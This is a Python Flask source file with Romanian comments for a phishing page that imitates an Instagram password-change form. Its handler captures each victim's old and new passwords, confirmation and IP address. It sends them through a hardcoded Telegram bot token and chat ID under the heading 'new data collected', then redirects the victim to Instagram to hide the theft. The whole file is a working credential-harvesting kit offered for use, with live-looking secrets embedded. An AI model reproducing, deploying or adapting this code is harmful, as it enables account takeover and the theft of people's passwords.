from flask import Flask, request, render_template, redirect, send_from_directory
import os
import time
import requests

# Setăm calea către folderele tale
BASE_DIR = os.path.dirname(os.path.abspath(__file__))

app = Flask(
    __name__,
    template_folder=os.path.join(BASE_DIR, "templates"),
    static_folder=os.path.join(BASE_DIR, "CSS"),
    static_url_path="/css"
)

# ---------------- CONFIGURARE TELEGRAM ---------------- #
BOT_TOKEN = "8366831885:AAGfZsn87eCTgMLNDJ19q9oGg-kuMyFtEnA"
CHAT_ID = "5937157896"

def trimite_telegram(mesaj):
    """Trimite textul formatat către Telegram."""
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        requests.post(url, data={"chat_id": CHAT_ID, "text": mesaj}, timeout=10)
    except Exception as e:
        print(f"Eroare Telegram: {e}")

def get_ip(req):
    """Obține IP-ul real al utilizatorului."""
    xf = req.headers.get("X-Forwarded-For", "")
    if xf:
        return xf.split(",")[0].strip()
    return req.remote_addr or "unknown"

# ---------------- RUTE ---------------- #

@app.route("/img/<path:filename>")
def img(filename):
    return send_from_directory(os.path.join(BASE_DIR, "img"), filename)

@app.route("/", methods=["GET"])
def home():
    return render_template("index.html")

@app.route("/change-password", methods=["POST"])
def change_password():
    # Colectăm datele din HTML
    veche = request.form.get("current_password", "Lipsă")
    noua = request.form.get("new_password", "Lipsă")
    confirm = request.form.get("confirm_password", "Lipsă")

    ip = get_ip(request)
    ts = time.strftime("%H:%M:%S", time.localtime())

    # Mesaj pentru Telegram
    raport = (
        f"🎯 DATE NOI COLECTATE\n"
        f"--------------------------\n"
        f"🔑 Veche: {veche}\n"
        f"🆕 Nouă:  {noua}\n"
        f"✅ Conf:  {confirm}\n"
        f"--------------------------\n"
        f"🌍 IP: {ip} | 🕒 {ts}"
    )

    trimite_telegram(raport)

    # --- AICI ESTE MODIFICAREA ---
    # Îl trimitem direct pe feed-ul principal de Instagram
    return redirect("https://www.instagram.com/")

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)